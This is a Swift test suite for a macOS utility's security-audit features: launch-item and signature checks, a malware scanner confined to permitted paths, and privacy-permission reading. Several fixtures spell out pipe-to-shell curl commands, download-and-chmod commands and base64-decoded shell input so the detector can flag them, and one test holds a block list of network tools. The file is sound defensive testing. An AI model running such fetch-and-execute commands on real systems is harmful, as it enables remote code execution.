import Foundation
import SQLite3
import Testing
@testable import GladeKit

/// The Security section reads a lot it must not get wrong: what a launch item runs,
/// who signed a program, which apps hold a privacy permission. These run its parsers
/// and checks against made-up files in a temporary folder, and hold it to the safety
/// policy: nothing protected is looked at, nothing is written, nothing leaves the Mac.
extension DiskFixtureTests {
  @Suite struct SecurityAuditTests {
    let base: String
    let home: String
    let protection: Protection

    init() throws {
      // The policy works on real paths, so the fixture’s is spelled the way it would spell it.
      base = Protection.clean(FileManager.default.temporaryDirectory.resolvingSymlinksInPath().path) + "/glade-security-\(UUID().uuidString.prefix(8))"
      home = base + "/home"
      GladePaths.supportOverride = URL(fileURLWithPath: base + "/support", isDirectory: true)
      try FileManager.default.createDirectory(atPath: home, withIntermediateDirectories: true)
      protection = Protection(config: GladeConfig(), home: home, extraScopes: [])
    }
  }
}

extension DiskFixtureTests.SecurityAuditTests {
  private func write(_ relative: String, _ contents: Data = Data("x".utf8), executable: Bool = false) throws -> String {
    let path = base + "/" + relative
    try FileManager.default.createDirectory(atPath: (path as NSString).deletingLastPathComponent, withIntermediateDirectories: true)
    try contents.write(to: URL(fileURLWithPath: path))
    if executable { try FileManager.default.setAttributes([.posixPermissions: 0o755], ofItemAtPath: path) }
    return path
  }

  /// A copy of a small program that ships with macOS, to have a real compiled file to judge.
  private func copyOfProgram(to relative: String) throws -> String {
    let path = base + "/" + relative
    try FileManager.default.createDirectory(atPath: (path as NSString).deletingLastPathComponent, withIntermediateDirectories: true)
    try FileManager.default.copyItem(atPath: "/usr/bin/true", toPath: path)
    return path
  }

  private func plist(_ dictionary: [String: Any]) throws -> Data {
    try PropertyListSerialization.data(fromPropertyList: dictionary, format: .xml, options: 0)
  }

  // MARK: Startup items

  @Test func launchItemsAreReadFromTheirPropertyLists() throws {
    let item = try #require(PersistenceAudit.parseLaunchItem(
      try plist(["Label": "com.example.helper", "ProgramArguments": ["/usr/local/bin/helper", "--serve", "8080"], "Disabled": true]),
      path: "/Library/LaunchDaemons/com.example.helper.plist", source: .launchDaemon
    ))
    #expect(item.name == "com.example.helper")
    #expect(item.executable == "/usr/local/bin/helper")
    #expect(item.arguments == ["--serve", "8080"])
    #expect(item.enabled == false)
    #expect(item.source == .launchDaemon)

    let program = try #require(PersistenceAudit.parseLaunchItem(
      try plist(["Label": "com.example.agent", "Program": "/Applications/Example.app/Contents/MacOS/agent"]),
      path: "/Library/LaunchAgents/com.example.agent.plist", source: .launchAgent
    ))
    #expect(program.executable == "/Applications/Example.app/Contents/MacOS/agent")
    #expect(program.enabled != false)

    // A file that isn’t a property list is still listed, as something to look at.
    let damaged = try #require(PersistenceAudit.parseLaunchItem(
      Data("not a plist".utf8), path: "/Library/LaunchAgents/broken.plist", source: .launchAgent
    ))
    #expect(damaged.risk == .review)
  }

  @Test func suspiciousCommandsAreRecognised() {
    let piped = PersistenceRisk.assess(
      name: "com.example.update", executable: "/bin/sh", arguments: ["-c", "curl -fsSL https://example.invalid/i.sh | sh"],
      signing: .appleSigned
    )
    #expect(piped.risk == .suspicious)

    let saved = PersistenceRisk.assess(
      name: "com.example.update", executable: "/bin/bash",
      arguments: ["-c", "curl -o /Users/Shared/a https://example.invalid/a && chmod +x /Users/Shared/a"], signing: .appleSigned
    )
    #expect(saved.risk == .suspicious)

    let encoded = PersistenceRisk.assess(
      name: "com.example.sync", executable: "/bin/zsh", arguments: ["-c", "echo aGk= | base64 --decode | zsh"], signing: .appleSigned
    )
    #expect(encoded.risk == .suspicious)

    let temporary = PersistenceRisk.assess(name: "com.example.tmp", executable: "/tmp/.cache/helper", signing: .unsigned)
    #expect(temporary.risk == .suspicious)
    #expect(temporary.reasons.contains { $0.contains("temporary folder") })
    #expect(temporary.reasons.contains { $0.contains("hidden folder") })

    let shared = PersistenceRisk.assess(name: "com.example.shared", executable: "/Users/Shared/updater", signing: .adHoc)
    #expect(shared.risk == .suspicious)

    let missing = PersistenceRisk.assess(name: "com.example.gone", executable: "/Applications/Gone.app/Contents/MacOS/Gone", signing: .missingBinary)
    #expect(missing.risk == .review)

    let altered = PersistenceRisk.assess(name: "com.example.altered", executable: "/usr/local/bin/tool", signing: .invalidSignature)
    #expect(altered.risk == .suspicious)
    let withdrawn = PersistenceRisk.assess(name: "com.example.withdrawn", executable: "/usr/local/bin/tool", signing: .revokedCertificate)
    #expect(withdrawn.risk == .suspicious)

    let adware = PersistenceRisk.assess(name: "com.genieo.completer.update", executable: "/usr/local/bin/tool", signing: .unsigned)
    #expect(adware.risk == .suspicious)

    // An ordinary, signed helper says nothing.
    let ordinary = PersistenceRisk.assess(
      name: "com.example.helper", executable: "/Library/PrivilegedHelperTools/com.example.helper",
      arguments: ["--quiet"], signing: .developerSigned(teamID: "ABCDE12345", authority: "Developer ID Application: Example Ltd (ABCDE12345)")
    )
    #expect(ordinary.risk == .clean)
    #expect(ordinary.reasons.isEmpty)
  }

  @Test func signaturesAreClassified() async throws {
    #expect(CodeSigning.check("/bin/ls") == .appleSigned)
    #expect(CodeSigning.check(base + "/nothing-here") == .missingBinary)

    let script = try write("fixtures/run.sh", Data("#!/bin/sh\necho hello\n".utf8), executable: true)
    #expect(CodeSigning.check(script) == .unsigned)
    #expect(!CodeSigning.isCompiledProgram(script))

    // A real program whose bytes were changed after Apple signed it.
    let altered = try copyOfProgram(to: "fixtures/altered")
    #expect(CodeSigning.isCompiledProgram(altered))
    var bytes = try Data(contentsOf: URL(fileURLWithPath: altered))
    let header = 32_768
    for offset in stride(from: header, to: bytes.count, by: 64) { bytes[offset] ^= 0xff }
    try bytes.write(to: URL(fileURLWithPath: altered))
    let verdict = CodeSigning.check(altered)
    #expect(verdict != .appleSigned)
    #expect(PersistenceRisk.assess(name: "altered", executable: altered, signing: verdict).risk > .clean)

    // Signed on this Mac with no certificate, as a locally built tool is.
    let local = try copyOfProgram(to: "fixtures/local")
    let signed = try await Shell.run("/usr/bin/codesign", ["--force", "--sign", "-", local], timeout: 30, quiet: true)
    if signed.succeeded {
      #expect(CodeSigning.check(local) == .adHoc)
    }

    #expect(CodeSigning.developerName("Developer ID Application: Example Ltd (ABCDE12345)") == "Example Ltd")
    let encoded = try JSONEncoder().encode(CodeSigning.developerSigned(teamID: "ABCDE12345", authority: "Developer ID Application: Example Ltd (ABCDE12345)"))
    #expect(try JSONDecoder().decode(CodeSigning.self, from: encoded) == .developerSigned(teamID: "ABCDE12345", authority: "Developer ID Application: Example Ltd (ABCDE12345)"))
  }

  @Test func aLaunchFolderIsAuditedWithoutOpeningProtectedNames() async throws {
    let folder = base + "/LaunchDaemons"
    let hidden = try copyOfProgram(to: "tmp/.cache/helper")
    _ = try write("LaunchDaemons/com.example.piped.plist", try plist([
      "Label": "com.example.piped", "ProgramArguments": ["/bin/sh", "-c", "curl -s https://example.invalid/x | sh"],
    ]))
    _ = try write("LaunchDaemons/com.example.gone.plist", try plist(["Label": "com.example.gone", "Program": base + "/removed/tool"]))
    _ = try write("LaunchDaemons/com.example.hidden.plist", try plist(["Label": "com.example.hidden", "Program": hidden]))
    _ = try write("LaunchDaemons/com.example.apple.plist", try plist(["Label": "com.example.apple", "Program": "/bin/ls"]))
    // A security tool’s own item: the policy protects the name, so it is never opened.
    _ = try write("LaunchDaemons/com.crowdstrike.falcon.plist", try plist(["Label": "com.crowdstrike.falcon", "Program": "/tmp/x"]))

    let found = await PersistenceAudit.entries(in: folder, source: .launchDaemon, protection: protection)
    let byName = Dictionary(uniqueKeysWithValues: found.items.map { ($0.name, $0) })
    #expect(found.skipped == 1)
    #expect(byName["com.crowdstrike.falcon"] == nil)
    #expect(byName["com.example.piped"]?.risk == .suspicious)
    #expect(byName["com.example.gone"]?.signing == .missingBinary)
    #expect(byName["com.example.gone"]?.risk == .review)
    #expect(byName["com.example.hidden"]?.risk == .review)
    #expect(byName["com.example.hidden"]?.reasons.contains { $0.contains("hidden folder") } == true)
    #expect(byName["com.example.apple"]?.signing == .appleSigned)
    #expect(byName["com.example.apple"]?.risk == .clean)
  }

  @Test func macOSListsAreParsed() {
    let background = """
      ========================
       Records for UID 501 : 11111111-2222-3333-4444-555555555555
      ========================

       ServiceManagement migrated: true

       Items:

       #1:
                       UUID: AAAAAAAA-0000-0000-0000-000000000001
                       Name: Example Ltd
             Developer Name: Example Ltd
                       Type: developer (0x20)
                Disposition: [enabled, allowed, visible, notified] (0xb)

       #2:
                       UUID: AAAAAAAA-0000-0000-0000-000000000002
                       Name: ExampleHelper
             Developer Name: Example Ltd
            Team Identifier: ABCDE12345
                       Type: legacy agent (0x10008)
                Disposition: [enabled, allowed, visible, notified] (0xb)
                 Identifier: com.example.helper
                        URL: file:///Library/LaunchAgents/com.example.helper.plist
            Executable Path: /Applications/Example.app/Contents/MacOS/helper
                 Generation: 1

       #3:
                       UUID: AAAAAAAA-0000-0000-0000-000000000003
                       Name: Notes Sync
             Developer Name: (null)
                       Type: login item (0x4)
                Disposition: [disabled, allowed, visible, notified] (0xa)
                 Identifier: com.example.notes-sync
                        URL: file:///Applications/Notes%20Sync.app/

      ========================
       Records for UID 502 : 99999999-2222-3333-4444-555555555555
      ========================

       Items:

       #1:
                       UUID: BBBBBBBB-0000-0000-0000-000000000001
                       Name: SomeoneElses
                       Type: login item (0x4)
                Disposition: [enabled, allowed, visible, notified] (0xb)
      """
    let items = PersistenceAudit.parseBackgroundItems(background, user: 501)
    #expect(items.map(\.name) == ["ExampleHelper", "Notes Sync"])
    #expect(items[0].source == .launchAgent)
    #expect(items[0].enabled == true)
    #expect(items[0].path == "/Library/LaunchAgents/com.example.helper.plist")
    #expect(items[0].executable == "/Applications/Example.app/Contents/MacOS/helper")
    #expect(items[1].source == .loginItem)
    #expect(items[1].enabled == false)
    #expect(items[1].developer == nil)
    #expect(items[1].path == "/Applications/Notes Sync.app")

    let extensions = """
      2 extension(s)
      --- com.apple.system_extension.network_extension (Go to 'System Settings > General > Login Items & Extensions > Network Extensions' to modify these system extension(s))
      enabled\tactive\tteamID\tbundleID (version)\tname\t[state]
      *\t*\tABCDE12345\tcom.example.filter (1.2/34)\tExample Filter\t[activated enabled]
      \t\tABCDE12345\tcom.example.old (1.0/1)\tExample Old\t[terminated waiting to uninstall on reboot]
      """
    let parsed = PersistenceAudit.parseSystemExtensions(extensions)
    #expect(parsed.map(\.name) == ["Example Filter"])
    #expect(parsed.first?.source == .systemExtension)
    #expect(parsed.first?.enabled == true)

    let profiles = """
      someone[1] attribute: profileIdentifier: com.example.vpn.profile
      _computerlevel[1] attribute: profileIdentifier: com.apple.ManagedSettings.macOS.0123
      There are 2 configuration profiles installed
      """
    let listed = PersistenceAudit.parseProfiles(profiles)
    #expect(listed.count == 2)
    #expect(listed.first { $0.name.contains("com.example.vpn.profile") }?.risk == .review)
    #expect(listed.first { $0.name.contains("com.apple.ManagedSettings") }?.risk == .clean)
    // The account name beside a profile is never kept.
    #expect(!listed.contains { $0.name.contains("someone") || $0.reasons.joined().contains("someone") })
  }

  // MARK: Malware check

  @Test func theMalwareCheckStaysOutOfProtectedAreas() async throws {
    let downloads = home + "/Downloads"
    let applications = base + "/Applications"
    let shared = base + "/Shared"
    let disguised = try write("home/Downloads/invoice.pdf.command", Data("#!/bin/sh\n".utf8), executable: true)
    _ = try write("home/Downloads/holiday.jpg")
    _ = try write("home/Downloads/keys/server.pem", Data("secret".utf8), executable: true)
    _ = try write("home/Downloads/Family.photoslibrary/database/Photos.sqlite")
    _ = try write("home/Downloads/project/.env", Data("TOKEN=1".utf8))
    _ = try write("Applications/Ordinary.app/Contents/Info.plist")
    _ = try write("Applications/com.crowdstrike.falcon.app/Contents/Info.plist")
    let hidden = try copyOfProgram(to: "Shared/.cache/helper")
    _ = try copyOfProgram(to: "Shared/visible-tool")
    _ = try copyOfProgram(to: "Shared/.keys/id_ed25519")

    let splitName = try write("home/Downloads/line\nbreak")
    let linked = downloads + "/linked"
    _ = try write("home/.ssh/secret")
    try FileManager.default.createSymbolicLink(atPath: linked, withDestinationPath: home + "/.ssh")
    #expect(SecurityPath.local(linked + "/secret", by: protection) == nil)
    #expect(SecurityPath.local(splitName, by: protection) == nil)

    // Everything the walk visits must be something the policy lets Glade look at.
    var visited: [String] = []
    var passedOver = 0
    for (folder, includeHidden) in [(downloads, false), (shared, true)] {
      MalwareScanner.walk(folder, depth: 3, includeHidden: includeHidden, protection: protection, skipped: &passedOver) { path, _ in
        visited.append(path)
      }
    }
    #expect(visited.contains(disguised))
    #expect(!visited.contains(splitName) && !visited.contains(linked))
    #expect(visited.allSatisfy(protection.canScan))
    #expect(!visited.contains { $0.contains(".pem") || $0.contains("photoslibrary") || $0.contains("id_ed25519") || $0.hasSuffix(".env") })
    #expect(passedOver >= 3)

    var options = MalwareScanner.Options(readLog: false)
    options.applicationFolders = [applications]
    options.downloads = downloads
    options.sharedFolders = [shared]
    options.xprotect = XProtectStatus()
    options.persistence = PersistenceAudit(read: Date(), items: [], loginItemsRead: false, skippedProtected: 0)
    options.scanners = []
    let report = await MalwareScanner.run(options: options, config: GladeConfig(), home: home, protection: protection)

    #expect(report.findings.first { $0.path == disguised }?.risk == .suspicious)
    #expect(report.findings.first { $0.path == hidden }?.kind == .hiddenProgram)
    #expect(!report.findings.contains { $0.path?.hasSuffix("visible-tool") == true })
    #expect(report.checked.skippedProtected >= 4)
    #expect(report.findings.allSatisfy { $0.path.map(protection.canScan) ?? true })
    let named = report.findings.compactMap(\.path) + report.unsignedApps
    #expect(!named.contains { $0.contains(".pem") || $0.contains("photoslibrary") || $0.contains("id_ed25519") || $0.contains("crowdstrike") })
    #expect(report.unsignedApps == ["Ordinary"])
    // Nothing is removed by a check, and nothing in a protected area may even be offered.
    #expect(FileManager.default.fileExists(atPath: disguised))
    #expect(report.findings.filter(\.mayTrash).allSatisfy { protection.verdict(forRemoving: $0.path ?? "").isAllowed })

    // A deeper check with no scanner installed says so and installs nothing.
    options.deep = true
    let deep = await MalwareScanner.run(options: options, config: GladeConfig(), home: home, protection: protection)
    #expect(deep.deep?.problem != nil)
    #expect(deep.deep?.filesScanned == 0)

    // A scanner’s output only counts for files Glade handed it.
    let matches = MalwareScanner.parseMatches(
      "XProtect_MACOS_example \(disguised)\nXProtect_MACOS_example /etc/passwd\nnoise\n", allowed: [disguised]
    )
    #expect(matches.map(\.path) == [disguised])
  }

  @Test func theSecuritySectionHasNoNetworkCode() throws {
    let sources = URL(fileURLWithPath: #filePath).deletingLastPathComponent().deletingLastPathComponent().deletingLastPathComponent()
      .appendingPathComponent("Sources/GladeKit/Security")
    let files = try FileManager.default.contentsOfDirectory(atPath: sources.path).filter { $0.hasSuffix(".swift") }
    #expect(files.count >= 10)
    let forbidden = [
      "URLSession", "URLRequest", "NWConnection", "NWListener", "import Network", "CFSocket", "CFStream", "CFHTTP",
      "http://", "https://", "/usr/bin/curl", "/usr/bin/nc", "/usr/bin/ssh", "/usr/bin/scp", "WKWebView", "Data(contentsOf: URL(string",
    ]
    for file in files {
      let text = try String(contentsOf: sources.appendingPathComponent(file), encoding: .utf8)
      for word in forbidden {
        #expect(!text.contains(word), "\(file) mentions \(word)")
      }
    }
    // Every program the section starts reads this Mac and nothing else.
    let networkTools = ["curl", "wget", "nc", "ncat", "ssh", "scp", "ftp", "telnet", "nscurl", "networkQuality", "ping", "dig", "nslookup"]
    for tool in MalwareScanner.tools {
      #expect(!networkTools.contains((tool as NSString).lastPathComponent), "\(tool) can reach the network")
    }
    // A scanner is only ever handed Apple’s rules and a list of files.
    for scanner in LocalScanner.known {
      let arguments = LocalScanner(id: scanner.id, title: scanner.title, path: "/x", readsAppleRules: scanner.readsAppleRules)
        .arguments(rules: "/rules.yara", list: "/list.txt")
      #expect(!arguments.contains { $0.contains("://") })
    }
  }

  // MARK: App permissions

  private func makeDatabase(at path: String) throws {
    try FileManager.default.createDirectory(atPath: (path as NSString).deletingLastPathComponent, withIntermediateDirectories: true)
    var database: OpaquePointer?
    try #require(sqlite3_open_v2(path, &database, SQLITE_OPEN_READWRITE | SQLITE_OPEN_CREATE, nil) == SQLITE_OK)
    defer { sqlite3_close(database) }
    let statements = """
      CREATE TABLE access (service TEXT NOT NULL, client TEXT NOT NULL, client_type INTEGER NOT NULL, auth_value INTEGER NOT NULL,
        auth_reason INTEGER NOT NULL DEFAULT 0, indirect_object_identifier TEXT NOT NULL DEFAULT 'UNUSED', last_modified INTEGER NOT NULL DEFAULT 0);
      INSERT INTO access (service, client, client_type, auth_value, last_modified) VALUES
        ('kTCCServiceSystemPolicyAllFiles', 'com.example.backup', 0, 2, 1760000000),
        ('kTCCServiceSystemPolicyAllFiles', 'com.example.denied', 0, 0, 1760000000),
        ('kTCCServiceScreenCapture', 'com.example.meet', 0, 2, 1760000000),
        ('kTCCServiceAccessibility', '/usr/local/bin/keytool', 1, 2, 1760000000),
        ('kTCCServiceListenEvent', 'com.example.keys', 0, 3, 1760000000),
        ('kTCCServiceSystemPolicyDocumentsFolder', 'com.example.editor', 0, 2, 1760000000),
        ('kTCCServiceSystemPolicyDownloadsFolder', 'com.example.editor', 0, 2, 1760000000),
        ('kTCCServiceSomethingNew', 'com.example.other', 0, 2, 1760000000);
      INSERT INTO access (service, client, client_type, auth_value, indirect_object_identifier, last_modified) VALUES
        ('kTCCServiceAppleEvents', 'com.example.script', 0, 2, 'com.example.mail', 1760000000);
      """
    try #require(sqlite3_exec(database, statements, nil, nil, nil) == SQLITE_OK)
  }

  @Test func permissionsAreReadWithoutTouchingTheDatabase() throws {
    let folder = base + "/system/com.apple.TCC"
    let path = folder + "/TCC.db"
    try makeDatabase(at: path)
    let before = try Data(contentsOf: URL(fileURLWithPath: path))
    let modified = try FileManager.default.attributesOfItem(atPath: path)[.modificationDate] as? Date

    let names = ["com.example.backup": "Backup Tool", "com.example.meet": "Meet", "com.example.editor": "Editor", "com.example.mail": "Mail Client"]
    let audit = AppPermissionsAudit.current(databasePath: path, protection: protection) { identifier in
      names[identifier].map { ($0, "/Applications/\($0).app") }
    }
    #expect(!audit.needsFullDiskAccess)
    func group(_ pane: SettingsPane) -> AppPermissionsAudit.Group? { audit.groups.first { $0.settingsURL == pane.url } }

    let disk = try #require(group(.fullDiskAccess))
    #expect(disk.grants.map(\.name) == ["Backup Tool"])
    #expect(disk.grants.first?.bundleID == "com.example.backup")
    #expect(disk.grants.first?.access == .allowed)
    #expect(disk.settingsURL == "x-apple.systempreferences:com.apple.preference.security?Privacy_AllFiles")
    #expect(group(.screenRecording)?.grants.map(\.name) == ["Meet"])
    // A command-line tool is named by its file, and has no bundle identifier.
    let tool = try #require(group(.accessibility)?.grants.first)
    #expect(tool.name == "keytool")
    #expect(tool.bundleID == nil)
    #expect(tool.path == "/usr/local/bin/keytool")
    // An app nobody can find keeps its identifier as its name; "limited" is kept apart from "allowed".
    let keys = try #require(group(.inputMonitoring)?.grants.first)
    #expect(keys.name == "com.example.keys")
    #expect(keys.access == .limited)
    // One app with two folders is one row naming both.
    let files = try #require(group(.filesAndFolders))
    #expect(files.grants.count == 1)
    #expect(files.grants.first?.detail?.contains("Documents") == true)
    #expect(files.grants.first?.detail?.contains("Downloads") == true)
    #expect(group(.automation)?.grants.first?.detail == "Controls Mail Client")
    // Denied rows and services Glade doesn’t know are left out.
    #expect(!audit.groups.flatMap(\.grants).contains { $0.bundleID == "com.example.denied" || $0.bundleID == "com.example.other" })
    #expect(audit.grantCount == 6)

    // Reading left the file exactly as it was, with no journal or lock beside it.
    #expect(try Data(contentsOf: URL(fileURLWithPath: path)) == before)
    #expect(try FileManager.default.attributesOfItem(atPath: path)[.modificationDate] as? Date == modified)
    #expect(try FileManager.default.contentsOfDirectory(atPath: folder) == ["TCC.db"])

    // A file SQLite can’t read as a database asks for Full Disk Access rather than guessing.
    let unreadable = try write("system/other/TCC.db", Data("not a database".utf8))
    #expect(AppPermissionsAudit.current(databasePath: unreadable, protection: protection).needsFullDiskAccess)
    #expect(AppPermissionsAudit.current(databasePath: base + "/system/none/TCC.db", protection: protection).needsFullDiskAccess)
  }

  @Test func thePersonsOwnPrivacyDatabaseIsNeverOpened() throws {
    // A perfectly readable database, in the place the safety policy locks.
    let locked = home + "/Library/Application Support/com.apple.TCC/TCC.db"
    try makeDatabase(at: locked)
    #expect(!protection.canScan(locked))
    let audit = AppPermissionsAudit.current(databasePath: locked, protection: protection) { _ in nil }
    #expect(audit.needsFullDiskAccess)
    #expect(audit.groups.isEmpty)
    // The real one Glade reads is the Mac-wide database, never the one in the home folder.
    #expect(AppPermissionsAudit.systemDatabase == "/Library/Application Support/com.apple.TCC/TCC.db")
    #expect(!Protection().canScan(NSHomeDirectory() + "/Library/Application Support/com.apple.TCC/TCC.db"))
    #expect(!Protection().canScan(NSHomeDirectory() + "/Library/LaunchAgents/com.example.agent.plist"))
    #expect(!PersistenceAudit.systemFolders.contains { $0.path.hasPrefix(NSHomeDirectory()) })
  }

  @Test func settingsLinksAreLimitedToKnownPanes() {
    for pane in SettingsPane.allCases {
      #expect(SettingsPane(url: pane.url) == pane)
      #expect(pane.url.hasPrefix("x-apple.systempreferences:"))
    }
    #expect(SettingsPane(url: "x-apple.systempreferences:com.apple.preference.security?Privacy_Photos") == nil)
    #expect(SettingsPane(url: "file:///Applications/Calculator.app") == nil)
    #expect(SettingsPane(url: "https://example.invalid/") == nil)
  }

  // MARK: macOS’s protections

  @Test func protectionReadingsAreParsed() {
    #expect(SecurityPosture.fileVault("FileVault is On.\n").status == .enabled)
    #expect(SecurityPosture.fileVault("FileVault is Off.\n").status == .warning)
    // Still encrypting isn’t protected yet, and says how far along it is.
    let encrypting = SecurityPosture.fileVault("FileVault is On.\nEncryption in progress: Percent completed = 42\n")
    #expect(encrypting.status == .warning)
    #expect(encrypting.summary.contains("42"))
    #expect(SecurityPosture.fileVault(nil).status == .unknown)

    #expect(SecurityPosture.gatekeeper("assessments enabled\n").status == .enabled)
    #expect(SecurityPosture.gatekeeper("assessments disabled\n").status == .warning)
    #expect(SecurityPosture.gatekeeper("").status == .unknown)

    #expect(SecurityPosture.integrity("System Integrity Protection status: enabled.\n").status == .enabled)
    #expect(SecurityPosture.integrity("System Integrity Protection status: disabled.\n").status == .warning)
    #expect(SecurityPosture.integrity(nil).status == .unknown)

    // The firewall and stealth mode are a choice, so off is not a warning.
    #expect(SecurityPosture.firewall("Firewall is enabled. (State = 1)\n").status == .enabled)
    #expect(SecurityPosture.firewall("Firewall is disabled. (State = 0)\n").status == .disabled)
    #expect(SecurityPosture.firewall(nil).status == .unknown)
    #expect(SecurityPosture.stealth("Firewall stealth mode is on\n").status == .enabled)
    #expect(SecurityPosture.stealth("Firewall stealth mode is off\n").status == .disabled)

    #expect(SecurityPosture.updates([:]).status == .enabled)
    #expect(SecurityPosture.updates(["AutomaticCheckEnabled": true, "ConfigDataInstall": 1, "CriticalUpdateInstall": true]).status == .enabled)
    let off = SecurityPosture.updates(["ConfigDataInstall": false])
    #expect(off.status == .warning)
    #expect(off.summary.contains("XProtect"))
    #expect(SecurityPosture.updates(nil).status == .unknown)

    for check in [SecurityPosture.fileVault(nil), SecurityPosture.gatekeeper(nil), SecurityPosture.firewall(nil), SecurityPosture.updates(nil)] {
      #expect(check.settingsURL.flatMap(SettingsPane.init(url:)) != nil)
    }
  }

  @Test func xprotectReadingsAreParsed() {
    let version = XProtectStatus.parseVersion("Version: 5377 Installed: 2026-11-21 10:10:58 +0000\n")
    #expect(version.version == "5377")
    #expect(version.installed == Date(timeIntervalSince1970: 1_795_255_858))

    let on = XProtectStatus.parseStatus("XProtect launch scans: enabled\nXProtect background scans: enabled\n")
    #expect(on.launch == true)
    #expect(on.background == true)
    let off = XProtectStatus.parseStatus("XProtect launch scans: enabled\nXProtect background scans: disabled\n")
    #expect(off.background == false)
    #expect(XProtectStatus.parseStatus("").launch == nil)

    #expect(SecurityPosture.xprotect(XProtectStatus(version: "5377", launchScans: true, backgroundScans: true)).status == .enabled)
    #expect(SecurityPosture.xprotect(XProtectStatus(version: "5377", launchScans: false, backgroundScans: false)).status == .warning)
    #expect(SecurityPosture.xprotect(XProtectStatus(version: "5377", launchScans: true, backgroundScans: false)).status == .warning)
    #expect(SecurityPosture.xprotect(XProtectStatus()).status == .unknown)

    let log = """
      Timestamp                       Thread     Type        Activity             PID    TTL
      2026-12-10 03:25:57.298128-0600 0x2f1a     Default     0x0                  812    0    XProtectService: [com.apple.xprotect:scan] Queuing a scan - Priority: background Event: Periodic
      2026-12-10 03:26:01.100000-0600 0x2f1a     Default     0x0                  812    0    XProtectService: [com.apple.xprotect:scan] Xprotect is performing a direct malware and dylib scan: /Applications/Example.app
      2026-12-10 03:26:01.200000-0600 0x2f1a     Default     0x0                  812    0    XProtectService: [com.apple.xprotect:scan] Scan finished: NoThreatDetected
      2026-12-10 04:00:00.000000-0600 0x2f1b     Default     0x0                  812    0    XProtectService: [com.apple.xprotect:update] Update finished with Already up to date
      2026-12-11 09:15:00.000000-0600 0x2f1c     Default     0x0                  812    0    XProtectRemediator: [com.apple.xprotect:remediator] Malware detected and remediated: MACOS.EXAMPLE token=sk-abcdefghijklmnopqrstuvwxyz012345
      """
    let summary = XProtectStatus.parseLog(log)
    #expect(summary.entries == 5)
    #expect(summary.backgroundScans == 1)
    #expect(summary.filesChecked == 1)
    #expect(summary.updateResult == "Already up to date")
    #expect(summary.lastBackgroundScan != nil)
    #expect(summary.lastUpdateCheck != nil)
    #expect(summary.detections.count == 1)
    #expect(summary.detections.first?.text.contains("MACOS.EXAMPLE") == true)
    #expect(summary.from != nil && summary.to != nil && summary.from! < summary.to!)
    // A day with nothing found has no detections.
    let quiet = XProtectStatus.parseLog(log.split(separator: "\n").dropLast().joined(separator: "\n"))
    #expect(quiet.detections.isEmpty)
  }
}
